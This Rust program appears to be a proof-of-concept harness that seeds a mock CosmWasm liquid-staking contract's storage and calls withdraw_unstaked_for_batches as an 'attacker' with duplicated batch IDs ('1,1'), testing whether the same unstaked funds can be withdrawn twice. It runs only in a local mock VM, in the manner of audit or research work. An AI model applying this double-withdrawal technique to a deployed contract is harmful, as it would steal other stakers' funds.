use cosmwasm_std::{Addr, BlockInfo, Coin, ContractInfo, Env, MessageInfo, Timestamp};
use cosmwasm_vm::call_execute_raw;
use cosmwasm_vm::testing::{mock_instance_with_balances, MOCK_CONTRACT_ADDR};
use serde_json::json;

fn key_join(parts: &[&[u8]], last: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    for p in parts {
        out.extend_from_slice(&(p.len() as u16).to_be_bytes());
        out.extend_from_slice(p);
    }
    out.extend_from_slice(last);
    out
}

fn set(inst: &mut cosmwasm_vm::Instance<cosmwasm_vm::testing::MockApi, cosmwasm_vm::testing::MockStorage, cosmwasm_vm::testing::MockQuerier>, k: Vec<u8>, v: Vec<u8>) {
    inst.with_storage(|s| {
        let (res, _) = cosmwasm_vm::Storage::set(s, &k, &v);
        res.unwrap();
        Ok::<(), cosmwasm_vm::VmError>(())
    }).unwrap();
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let wasm_path = args.get(1).map(|s| s.as_str()).unwrap_or("/tmp/hub142.wasm");
    let dup = args.get(2).map(|s| s.as_str()).unwrap_or("1,1");
    let wasm = std::fs::read(wasm_path).expect("read wasm");
    let coin = Coin { denom: "ubbn".into(), amount: 1_000_000_000u128.into() };
    let mut inst = mock_instance_with_balances(&wasm, &[(MOCK_CONTRACT_ADDR, &[coin.clone()])]);

    let env = Env {
        block: BlockInfo { height: 12345, time: Timestamp::from_seconds(1_600_000_000), chain_id: "bbn-test".into() },
        transaction: None,
        contract: ContractInfo { address: Addr::unchecked(MOCK_CONTRACT_ADDR) },
    };
    let attacker = "bbn1attacker000000000000000000000000000000";
    let info = MessageInfo { sender: Addr::unchecked(attacker), funds: vec![] };

    let state = json!({
        "lst_exchange_rate": "1.000000000000000000",
        "total_staked_amount": "691030472615",
        "last_index_modification": 0,
        "unclaimed_unstaked_balance": "122852493",
        "last_unbonded_time": 1500000000u64,
        "last_processed_batch": 0
    });
    let params = json!({
        "epoch_length": 7200,
        "staking_coin_denom": "ubbn",
        "unstaking_period": 1000,
        "paused": false
    });
    let config = json!({
        "owner": "bbn1owner000000000000000000000000000000000",
        "reward_dispatcher_contract": null,
        "validators_registry_contract": null,
        "lst_token": null
    });
    let current_batch = json!({"id": 2, "requested_lst_token_amount": "0"});
    let pending = json!({
        "staking_epoch_length_blocks": 1,
        "staking_epoch_start_block_height": 0,
        "pending_staking_amount": "0",
        "pending_unstaking_amount": "0"
    });
    let hist = json!({
        "batch_id": 1,
        "time": 1500000000u64,
        "lst_token_amount": "122852493",
        "lst_applied_exchange_rate": "1.000000000000000000",
        "lst_withdraw_rate": "1.000000000000000000",
        "released": false
    });

    set(&mut inst, b"state".to_vec(), serde_json::to_vec(&state).unwrap());
    set(&mut inst, b"parameters".to_vec(), serde_json::to_vec(&params).unwrap());
    set(&mut inst, b"config".to_vec(), serde_json::to_vec(&config).unwrap());
    set(&mut inst, b"current_batch".to_vec(), serde_json::to_vec(&current_batch).unwrap());
    set(&mut inst, b"pending_delegation".to_vec(), serde_json::to_vec(&pending).unwrap());
    let hkey = key_join(&[b"unstake_history"], &1u64.to_be_bytes());
    set(&mut inst, hkey, serde_json::to_vec(&hist).unwrap());
    let wkey = key_join(&[b"unstake_wait_list", attacker.as_bytes()], &1u64.to_be_bytes());
    set(&mut inst, wkey, serde_json::to_vec(&"122852493").unwrap());

    let ids: Vec<u64> = dup.split(',').map(|x| x.trim().parse().unwrap()).collect();
    let msg = json!({"withdraw_unstaked_for_batches": {"batch_ids": ids}});
    let env_b = serde_json::to_vec(&env).unwrap();
    let info_b = serde_json::to_vec(&info).unwrap();
    let msg_b = serde_json::to_vec(&msg).unwrap();
    let out = call_execute_raw(&mut inst, &env_b, &info_b, &msg_b).expect("call_execute_raw");
    println!("RAW_OUTPUT={}", String::from_utf8_lossy(&out));
    let parsed: serde_json::Value = serde_json::from_slice(&out).unwrap();
    println!("PARSED_PRETTY={}", serde_json::to_string_pretty(&parsed).unwrap());
    // read state after execution
    let st = inst.with_storage(|s| {
        let (res, _) = cosmwasm_vm::Storage::get(s, b"state");
        Ok::<_, cosmwasm_vm::VmError>(res.unwrap())
    }).unwrap().unwrap();
    println!("STATE_AFTER={}", String::from_utf8_lossy(&st));
}
